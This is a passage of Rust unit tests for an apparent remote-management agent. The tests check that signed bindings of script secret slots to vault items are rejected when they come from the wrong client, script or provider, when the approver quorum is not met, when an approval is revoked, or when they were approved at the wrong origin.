        ORIGIN,
    );
    assert!(matches!(
        w.check(&w.bound_task(&[("api_key", item)], vec![ours, again]))
            .unwrap_err(),
        Rejected::Binding(slot, _) if slot == "api_key"
    ));
}

#[test]
fn a_binding_is_for_one_client_script_and_bound_slot() {
    let item = Uuid::now_v7();
    let w = world(1, 1)
        .with_slots(&["api_key", "admin"])
        .with_bound("api_key");
    let refused = |b: BindingStatement, items: &[(&str, Uuid)]| {
        let task = w.bound_task(items, vec![w.binding(&b, &[0], ORIGIN)]);
        match w.check(&task).unwrap_err() {
            Rejected::Binding(_, why) => why,
            other => panic!("{other:?}"),
        }
    };
    // Another client's binding: its item never reaches this device.
    let why = refused(
        w.binding_statement("api_key", Uuid::now_v7(), item),
        &[("api_key", item)],
    );
    assert!(why.contains("another organization"), "{why}");
    // Another script's.
    let mut b = w.binding_statement("api_key", w.client, item);
    b.script_id = Uuid::now_v7();
    assert!(refused(b, &[("api_key", item)]).contains("another script"));
    // A slot the statement doesn't bind.
    let b = w.binding_statement("admin", w.client, item);
    assert!(refused(b, &[("api_key", item), ("admin", item)]).contains("doesn't bind"));
    // Another provider's.
    let mut b = w.binding_statement("api_key", w.client, item);
    b.provider_org_id = Uuid::now_v7();
    assert!(refused(b, &[("api_key", item)]).contains("another provider"));
    // Not a binding at all.
    let mut b = w.binding_statement("api_key", w.client, item);
    b.kind = "script".into();
    assert!(refused(b, &[("api_key", item)]).contains("not a binding"));
}

#[test]
fn a_binding_needs_the_quorum_of_authorised_unrevoked_approvers() {
    let item = Uuid::now_v7();
    let mut w = world(2, 2).with_slots(&["api_key"]).with_bound("api_key");
    let statement = w.binding_statement("api_key", w.client, item);
    let items = [("api_key", item)];
    let check = |w: &World, b: SignedBinding| {
        let mut task = w.bound_task(&items, vec![b]);
        task.approvals = vec![w.approval(0, ORIGIN), w.approval(1, ORIGIN)];
        w.check(&task)
    };
    assert!(check(&w, w.binding(&statement, &[0, 1], ORIGIN)).is_ok());
    // One approver twice is one approval.
    let twice = w.binding(&statement, &[0, 0], ORIGIN);
    assert!(matches!(check(&w, twice), Err(Rejected::Binding(_, why)) if why.contains("1 of 2")));
    // Unsigned.
    let unsigned = w.binding(&statement, &[], ORIGIN);
    assert!(
        matches!(check(&w, unsigned), Err(Rejected::Binding(_, why)) if why.contains("0 of 2"))
    );
    // An approval of another statement (say, the same binding for another
    // item) doesn't count for this one.
    let mut swapped = w.binding(&statement, &[0, 1], ORIGIN);
    swapped.approvals[1] = w
        .binding(
            &w.binding_statement("api_key", w.client, Uuid::now_v7()),
            &[1],
            ORIGIN,
        )
        .approvals
        .remove(0);
    assert!(matches!(check(&w, swapped), Err(Rejected::Binding(..))));
    // An approver the policy no longer lists.
    let signed = w.binding(&statement, &[0, 1], ORIGIN);
    let mut dropped = w.policy.clone();
    dropped.approvers.remove(1);
    let mut task = w.bound_task(&items, vec![signed.clone()]);
    task.approvals = vec![w.approval(0, ORIGIN), w.approval(1, ORIGIN)];
    dropped.approvals.quorum.default = 1;
    let mut needs_two = dropped.clone();
    needs_two.approvals.quorum.default = 2;
    assert!(verify(&task, &dropped, &w.device, NOW, |_| false).is_ok());
    assert!(matches!(
        verify(&task, &needs_two, &w.device, NOW, |_| false),
        Err(Rejected::Approvals { .. })
    ));
    // Revoked in the signed policy: the binding no longer counts, whenever
    // the task was issued.
    w.policy
        .revoked_approvals
        .push(approval_id(&signed.approvals[1]));
    assert!(matches!(check(&w, signed), Err(Rejected::Binding(_, why)) if why.contains("1 of 2")));
}

#[test]
fn a_clients_own_approvers_bind_only_for_their_own_devices() {
    const PORTAL_RP: &str = "portal.example.com";
    const PORTAL: &str = "https://portal.example.com";
    let item = Uuid::now_v7();
    let mut w = world(1, 1).with_slots(&["api_key"]).with_bound("api_key");
    let contact = |w: &mut World, org: Uuid| {
        let (p, pq) = (SoftPasskey::new(), ApproverPqKey::generate().unwrap().0);
        w.policy.approvers.push(Approver {
            id: Uuid::now_v7(),
            name: "Client contact".into(),
            key: ApproverKey {
                passkey: p.credential(),
                ml_dsa_87: Some(pq.public()),
            },
            client_org_id: Some(org),
        });
        (p, pq)
    };
    let client = w.client;
    let (ours, ours_pq) = contact(&mut w, client);
    let (theirs, theirs_pq) = contact(&mut w, Uuid::now_v7());
    w.policy.approvals.client_rp = Some(huxley_agent_proto::policy::RelyingParty {
        rp_id: PORTAL_RP.into(),
        origins: vec![PORTAL.into()],
    });
    let statement = w.binding_statement("api_key", w.client, item);
    let bytes = serde_json::to_vec(&statement).unwrap();
    let sign = |p: &SoftPasskey, pq: &ApproverPqKey, rp: &str, origin: &str| Approval {
        statement: b64(&bytes),
        assertion: p.assert(rp, origin, &digest(&bytes), UP_UV),
        ml_dsa_87: Some(pq.sign(&bytes).unwrap()),
    };
    let task = |w: &World, approvals: Vec<Approval>| {
        w.bound_task(
            &[("api_key", item)],
            vec![SignedBinding {
                statement: b64(&bytes),
                approvals,
            }],
        )
    };
    // The client's own approver, in the portal, binds for its devices.
    assert!(
        w.check(&task(&w, vec![sign(&ours, &ours_pq, PORTAL_RP, PORTAL)]))
            .is_ok()
    );
    // Not at the staff app's relying party.
    assert!(matches!(
        w.check(&task(&w, vec![sign(&ours, &ours_pq, RP, ORIGIN)])),
        Err(Rejected::Binding(..))
    ));
    // Another client's approver isn't authorised for this client.
    assert!(matches!(
        w.check(&task(
            &w,
            vec![sign(&theirs, &theirs_pq, PORTAL_RP, PORTAL)]
        )),
        Err(Rejected::Binding(..))
    ));
    // When the client asks for co-approval, the MSP's alone isn't enough.
    w.policy.approvals.client_quorum.insert(w.client, 1);
    let msp = w.binding(&statement, &[0], ORIGIN).approvals.remove(0);
    let client_script_approval = Approval {
        statement: b64(&w.statement),
        assertion: ours.assert(PORTAL_RP, PORTAL, &digest(&w.statement), UP_UV),
        ml_dsa_87: Some(ours_pq.sign(&w.statement).unwrap()),
    };
    let mut only_msp = task(&w, vec![msp.clone()]);
    only_msp.approvals.push(client_script_approval.clone());
    assert!(matches!(
        w.check(&only_msp),
        Err(Rejected::Binding(_, why)) if why.contains("organization's own")
    ));
    let mut both = task(&w, vec![msp, sign(&ours, &ours_pq, PORTAL_RP, PORTAL)]);
    both.approvals.push(client_script_approval);
    assert!(w.check(&both).is_ok());
}

#[test]
fn a_slot_both_listed_and_bound_takes_either() {
    let (listed, bound, other) = (Uuid::now_v7(), Uuid::now_v7(), Uuid::now_v7());
    let w = world(1, 1)
        .with_slots(&["api_key"])
        .with_allowed("api_key", &[listed])
        .with_bound("api_key");
    let binding = w.binding(
        &w.binding_statement("api_key", w.client, bound),
        &[0],
        ORIGIN,
    );
    // The listed item needs no binding (the clients without one).
    assert!(
        w.check(&w.bound_task(&[("api_key", listed)], Vec::new()))
            .is_ok()
    );
    // The client's bound item.
    assert!(
        w.check(&w.bound_task(&[("api_key", bound)], vec![binding.clone()]))
            .is_ok()
    );
    // Anything else.
    assert_eq!(
        w.check(&w.bound_task(&[("api_key", other)], vec![binding]))
            .unwrap_err(),
        Rejected::Unbound("api_key".into())
    );
}

#[test]
fn a_cli_only_script_needs_its_bindings_approved_in_the_cli() {
    let item = Uuid::now_v7();
    let mut w = world(1, 1).with_slots(&["api_key"]).with_bound("api_key");
    w.policy.approvals.cli_only_scripts.push(w.script_id());
    let statement = w.binding_statement("api_key", w.client, item);
    let mut task = w.bound_task(
        &[("api_key", item)],
        vec![w.binding(&statement, &[0], ORIGIN)],
    );
    task.approvals = vec![w.approval(0, "huxley-cli:")];
    assert!(matches!(w.check(&task), Err(Rejected::Binding(..))));
    task.bindings = vec![w.binding(&statement, &[0], "huxley-cli:")];
    assert!(w.check(&task).is_ok());
}

#[test]
fn a_bound_slot_must_be_declared_and_adhoc_runs_take_no_bindings() {
    let w = world(1, 1).with_slots(&["api_key"]).with_bound("other");
    assert!(matches!(
        w.check(&w.sealed_task(&[("api_key", Uuid::now_v7())]))
            .unwrap_err(),
        Rejected::Statement(_)
    ));
    let w = adhoc_world();
    let mut task = w.adhoc_task(&w.envelope());
    task.bindings = vec![SignedBinding {
        statement: b64(b"{}"),
        approvals: Vec::new(),
    }];
    assert!(matches!(
        w.check(&task).unwrap_err(),
        Rejected::Statement(_)
    ));
}

#[test]
fn bound_slots_and_bindings_keep_older_bytes_when_there_are_none() {
    let old = r#"{"kind":"script","v":1,"providerOrgId":"0193d000-0000-7000-8000-000000000001","orgId":"0193d000-0000-7000-8000-000000000001","scriptId":"0193d000-0000-7000-8000-000000000002","key":"k","name":"N","language":"pwsh","version":1,"runAs":"system","sourceSha384":"s","parametersSha384":"p","secrets":["api_key"]}"#;
    let mut parsed: ScriptStatement = serde_json::from_str(old).unwrap();
    assert_eq!(parsed.bound_secrets, Vec::<String>::new());
    assert_eq!(serde_json::to_string(&parsed).unwrap(), old);
    parsed.bound_secrets = vec!["api_key".into()];
    assert!(
        serde_json::to_string(&parsed)
            .unwrap()
            .ends_with(r#""secrets":["api_key"],"boundSecrets":["api_key"]}"#)
    );
    // What a binding approver signs, exactly.
    let binding = BindingStatement {
        kind: "secret-binding".into(),
        v: 1,
        provider_org_id: "0193d000-0000-7000-8000-000000000001".parse().unwrap(),
        binding_id: "0193d000-0000-7000-8000-000000000004".parse().unwrap(),
        script_id: "0193d000-0000-7000-8000-000000000002".parse().unwrap(),
        slot: "api_key".into(),
        client_org_id: "0193d000-0000-7000-8000-000000000005".parse().unwrap(),
        item_id: "0193d000-0000-7000-8000-000000000003".parse().unwrap(),
        issued_at: 1_800_000_000,
    };
    assert_eq!(
        serde_json::to_string(&binding).unwrap(),
        r#"{"kind":"secret-binding","v":1,"providerOrgId":"0193d000-0000-7000-8000-000000000001","bindingId":"0193d000-0000-7000-8000-000000000004","scriptId":"0193d000-0000-7000-8000-000000000002","slot":"api_key","clientOrgId":"0193d000-0000-7000-8000-000000000005","itemId":"0193d000-0000-7000-8000-000000000003","issuedAt":1800000000}"#
    );
    // A task without bindings reads as before.
    let w = world(1, 1);
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    assert!(!serde_json::to_string(&task).unwrap().contains("bindings"));
}
